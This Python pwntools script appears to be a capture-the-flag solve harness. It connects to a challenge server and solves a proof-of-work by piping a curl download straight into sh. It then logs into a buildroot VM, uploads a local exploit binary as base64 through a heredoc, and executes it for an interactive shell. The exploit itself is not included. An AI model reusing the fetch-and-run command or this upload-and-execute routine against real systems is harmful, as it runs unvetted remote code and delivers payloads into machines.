#!/usr/bin/env python3
from pwn import *
import base64
import time
import subprocess
import re

HOST = "34.26.243.6"
PORT = 5000

def solve_pow(challenge):
    match = re.search(r'curl -sSfL https://pwn.red/pow \| sh -s (.+)', challenge)
    if not match:
        return None
    pow_args = match.group(1)
    print(f"[*] Solving PoW...")
    result = subprocess.run(
        f"curl -sSfL https://pwn.red/pow | sh -s {pow_args}",
        shell=True, capture_output=True, timeout=120
    )
    return result.stdout.decode().strip()

def main():
    with open("solve_tiny", "rb") as f:
        data = f.read()
    b64 = base64.b64encode(data).decode()
    print(f"[*] Binary: {len(data)} bytes, b64: {len(b64)}")

    io = remote(HOST, PORT)
    data_recv = io.recvuntil(b"solution:", timeout=60).decode()
    sol = solve_pow(data_recv)
    if not sol:
        print("[-] PoW fail")
        return

    io.sendline(sol.encode())
    print("[*] Waiting boot...")
    io.recvuntil(b"buildroot login:", timeout=120)

    io.sendline(b"ctf")
    time.sleep(2)
    try: io.recv(timeout=1)
    except: pass

    print("[*] Uploading via heredoc...")
    io.sendline(b"cat > /tmp/e.b64 << 'ENDOFFILE'")
    time.sleep(0.1)

    chunk_size = 2000
    for i in range(0, len(b64), chunk_size):
        io.send(b64[i:i+chunk_size].encode() + b"\n")
        if (i // chunk_size) % 50 == 0:
            print(f"[*] {i//1000}k/{len(b64)//1000}k")
        time.sleep(0.01)

    io.sendline(b"ENDOFFILE")
    time.sleep(1)

    print("[*] Decoding and running...")
    io.sendline(b"base64 -d /tmp/e.b64 > /tmp/e && chmod +x /tmp/e")
    time.sleep(1)
    io.sendline(b"ls -la /tmp/e && file /tmp/e")
    time.sleep(1)
    
    try:
        out = io.recv(timeout=2)
        print(out.decode(errors='ignore')[-500:])
    except: pass

    io.sendline(b"/tmp/e")
    io.interactive()

if __name__ == "__main__":
    main()
